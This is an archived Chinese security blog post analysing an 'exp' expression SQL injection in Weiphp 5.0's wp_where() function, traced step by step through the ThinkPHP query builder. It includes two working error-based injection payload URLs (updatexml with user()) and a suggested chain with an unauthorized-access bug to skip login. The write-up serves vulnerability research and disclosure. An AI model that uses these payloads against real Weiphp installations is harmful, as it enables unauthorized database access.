---
title: Weiphp exp表达式注入 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/weiphp-exp-sql
published_at: '2019-12-11'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Weiphp
- PHP
- SQL
summary: 在elseif语句中，如果传入的字段是数组，并且下标为0的值为exp，那么会执行 Db::raw()来进行表达式查询。
license: 版权归原作者所有
content_hash: sha256:5cd69018efc8a6ffca6f1db5d828d869e69afbd299e43cdb8c549d385bf2996b
---

> **原文标题**：Weiphp exp表达式注入 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/weiphp-exp-sql>
> **发布日期**：2019-12-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Weiphp exp表达式注入

在elseif语句中，如果传入的字段是数组，并且下标为0的值为exp，那么会执行 Db::raw()来进行表达式查询。

Y4er2019年12月11日4 分钟阅读

[#Weiphp](/tags/Weiphp/)[#PHP](/tags/PHP/)[#SQL](/tags/SQL/)

文章目录

[payload](#payload)[分析](#分析)[影响范围](#影响范围)

和thinkphp3.2.3的exp注入类似。

## payload

```
http://php.local/public/index.php/home/index/bind_follow/?publicid=1&is_ajax=1&uid[0]=exp&uid[1]=) and updatexml(1,concat(0x7e,user(),0x7e),1) -- +
```

## 分析

\app\home\controller\Index::bind_follow()

![20191211101117](./images/01.webp)

uid直接通过`I()`获取

```php
<?php
function I($name, $default = '', $filter = null, $datas = null)
{
    return input($name, $default, $filter);
}
```

然后经过 `wp_where()` -> `where()` -> `find()`函数

```php
<?php
$info = M('user_follow')->where(wp_where($map))->find();
```

跟进 `wp_where()`

```php
<?php
function wp_where($field)
{
    if (!is_array($field)) {
        return $field;
    }

    $res = [];
    foreach ($field as $key => $value) {
        if (is_numeric($key) || (is_array($value) && count($value) == 3)) {
            if (strtolower($value[1]) == 'exp' && !is_object($value[2])) {
                $value[2] = Db::raw($value[2]);
            }
            $res[] = $value;
        } elseif (is_array($value)) {
            if (strtolower($value[0]) == 'exp' && !is_object($value[1])) {
                $value[1] = Db::raw($value[1]);
            }
            $res[] = [
                $key,
                $value[0],
                $value[1]
            ];
        } else {
            $res[] = [
                $key,
                '=',
                $value
            ];
        }
    }
    //    dump($res);
    return $res;
}
```

在elseif语句中，如果传入的字段是数组，并且下标为0的值为exp，那么会执行 `Db::raw()`来进行表达式查询

![20191211102436](./images/02.webp)

跟进 `Db::raw()` 进入到 `\think\Db::__callStatic`，`$method`为 `raw()`

```php
<?php
public static function __callStatic($method, $args)
{
    return call_user_func_array([static::connect(), $method], $args);
}
```

call_user_func_array回调`[static::connect(),$method]`，跟进`static::connect()`

```php
<?php
public static function connect($config = [], $name = false, $query = '')
{
    // 解析配置参数
    $options = self::parseConfig($config ?: self::$config);

    $query = $query ?: $options['query'];

    // 创建数据库连接对象实例
    self::$connection = Connection::instance($options, $name);

    return new $query(self::$connection);
}
```

![20191211102708](./images/03.webp)

返回的是`\think\db\Query`类，那么call_user_func_array回调的就是`\think\db\Query`类下的 `raw()` 方法。

继续跟进

```php
<?php
//\think\db\Query::raw
public function raw($value)
{
    return new Expression($value);
}
```

发现返回的是一个表达式，最后`wp_where()`返回`res`

![20191211103106](./images/04.webp)

进入到where()

```php
<?php
public function where($field, $op = null, $condition = null)
{
    $param = func_get_args();
    array_shift($param);
    return $this->parseWhereExp('AND', $field, $op, $condition, $param);
}
```

进入`parseWhereExp()`

```php
<?php
protected function parseWhereExp($logic, $field, $op, $condition, array $param = [], $strict = false)
{
    ...省略
    if ($field instanceof Expression) {
        return $this->whereRaw($field, is_array($op) ? $op : [], $logic);
    } elseif ($strict) {
        // 使用严格模式查询
        $where = [$field, $op, $condition, $logic];
    } elseif (is_array($field)) {
        // 解析数组批量查询
        return $this->parseArrayWhereItems($field, $logic);
    }
    ...省略
    return $this;
}
```

满足elseif是数组条件，进入到 `parseArrayWhereItems()`

```php
<?php
protected function parseArrayWhereItems($field, $logic)
{
    if (key($field) !== 0) {
        $where = [];
        foreach ($field as $key => $val) {
            if ($val instanceof Expression) {
                $where[] = [$key, 'exp', $val];
            } elseif (is_null($val)) {
                $where[] = [$key, 'NULL', ''];
            } else {
                $where[] = [$key, is_array($val) ? 'IN' : '=', $val];
            }
        }
    }
    else {
        // 数组批量查询
        $where = $field;
    }

    if (!empty($where)) {
        $this->options['where'][$logic] = isset($this->options['where'][$logic]) ? array_merge($this->options['where'][$logic], $where) : $where;
    }

    return $this;
}
```

合并where条件之后返回`$this`，然后进入到find()函数

```php
<?php
public function find($data = null)
{
    if ($data instanceof Query) {
        return $data->find();
    } elseif ($data instanceof \Closure) {
        $data($this);
        $data = null;
    }

    $this->parseOptions();

    if (!is_null($data)) {
        // AR模式分析主键条件
        $this->parsePkWhere($data);
    }

    $this->options['data'] = $data;

    $result = $this->connection->find($this);

    if ($this->options['fetch_sql']) {
        return $result;
    }

    // 数据处理
    if (empty($result)) {
        return $this->resultToEmpty();
    }

    if (!empty($this->model)) {
        // 返回模型对象
        $this->resultToModel($result, $this->options);
    } else {
        $this->result($result);
    }

    return $result;
}
```

进入`$this->connection->find($this)`

```php
<?php
public function find(Query $query)
{
    // 分析查询表达式
    $options = $query->getOptions();
    $pk      = $query->getPk($options);

    $data = $options['data'];
    $query->setOption('limit', 1);
    ...

    $query->setOption('data', $data);

    // 生成查询SQL
    $sql = $this->builder->select($query);

    $query->removeOption('limit');

    $bind = $query->getBind();

    if (!empty($options['fetch_sql'])) {
        // 获取实际执行的SQL语句
        return $this->getRealSql($sql, $bind);
    }

    // 事件回调
    $result = $query->trigger('before_find');

    if (!$result) {
        // 执行查询
        $resultSet = $this->query($sql, $bind, $options['master'], $options['fetch_pdo']);

        if ($resultSet instanceof \PDOStatement) {
            // 返回PDOStatement对象
            return $resultSet;
        }

        $result = isset($resultSet[0]) ? $resultSet[0] : null;
    }
    ...

        return $result;
}
```

![20191211104045](./images/05.webp)

在`$this->builder->select($query)`生成SQL语句，带入恶意SQL

![20191211104703](./images/06.webp)

造成注入。

![20191211104738](./images/07.webp)

## 影响范围

2019/12/11 weiphp5.0官网最新版

所有使用了 `wp_where()` 函数并且参数可控的SQL查询均受到影响，前台后台均存在注入。

![20191211110406](./images/08.webp)

需要登录的点可以配合之前写的《weiphp多数模块存在未授权访问》来绕过登录进行注入。

比如

```
http://php.local/public/index.php/weixin/message/_send_by_group
POST:group_id[0]=exp&group_id[1]=) and updatexml(1,concat(0x7e,user(),0x7e),1) --
```

![20191211105553](./images/09.webp)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**ysoserial CommonsCollections 5 反序列化分析**](/posts/ysoserial-commonscollections-5/)

[下一篇 →**Weiphp5 未授权访问**](/posts/weiphp5-unauthorized/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年4月3日3 分钟阅读

## [记一次由百度云会员引起的渗透](/posts/faka-hack/)

前天找了点域渗透的环境和资料，都是百度云盘存储的，一个镜像十几个g，下不下来，发现网上有卖百度云VIP账号的，都是一些发卡网，刚好自己最近在学代码审计，就想着下载一套源码自己看看能不能审出漏洞。没想到还真看出来了点东西。

[#PHP](/tags/PHP/)[#SQL](/tags/SQL/)[#vip](/tags/vip/)

[→](/posts/faka-hack/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)
